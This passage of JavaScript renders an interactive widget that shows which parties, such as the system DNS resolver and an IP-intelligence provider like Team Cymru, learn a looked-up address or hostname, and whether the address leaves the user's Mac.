    function draw() {
      var w = WHO[st.p], H = HC(), kind = H.hostInfo(st.a).kind, priv = H.NONINTERNET[kind], sends = w.leaves && !priv;
      ctl.innerHTML = '<div class="hc-row"><span class="hc-lab">Provider</span>' + chips(WHO_PROV, st.p, 'data-p') + '</div><div class="hc-row"><span class="hc-lab">Address</span>' + chips(examples, st.a, 'data-a') + '</div>' +
        '<label class="hc-chk"><input type="checkbox" data-typed' + (st.typed ? ' checked' : '') + '><span>You typed a <b>name</b> (<code>shop.example</code>) and the address came from resolving it</span></label>';
      var rows = [
        ['Your Mac’s resolver (system DNS)', (st.typed ? 'The name <code>shop.example</code>, and the questions about its records and the reverse name.' : 'The reverse-name question for the address.') + (st.p === 'cymru' && sends ? ' <b>And the address</b>, inside the Team Cymru question.' : ''), true],
        ['The provider', priv ? esc(H.KIND[kind]) + '. This address is never sent anywhere for public-IP intelligence.' : w.provider, sends],
        ['The name you typed', 'Never sent to a provider: only the address is.', false]
      ];
      out.innerHTML = '<table class="hc-t"><thead><tr><th>Who</th><th>What they learn</th></tr></thead><tbody>' + rows.map(function (x) { return '<tr><th>' + esc(x[0]) + '</th><td>' + x[1] + '</td></tr>'; }).join('') + '</tbody></table>' +
        '<div class="hc-verdict ' + (sends ? 'hc-warn' : 'hc-ok') + '"><b>' + (sends ? 'Address leaves your Mac' : 'Address stays on your Mac') + '</b><span>' + (priv ? 'Nothing to look up.' : esc('You get: ' + w.gives)) + '</span></div>' +
        '<p class="hc-fine">Country-level answers are far more reliable than city-level ones in any IP database. A registry file says where the holder registered the block, which is usually, not always, where it is used.</p>';
    }
    ctl.addEventListener('click', function (e) { var b = e.target.closest('[data-p],[data-a]'); if (!b) return; if (b.hasAttribute('data-p')) st.p = b.getAttribute('data-p'); else st.a = b.getAttribute('data-a'); draw(); });
    ctl.addEventListener('change', function (e) { if (e.target.hasAttribute('data-typed')) { st.typed = e.target.checked; draw(); } });
    draw();
    return r;
  }

  W.hcpolicy = policy; W.hcresolve = resolveLab; W.hcheaders = headersLab; W.hcmap = mapLab; W.hcwho = whoLab;
})();
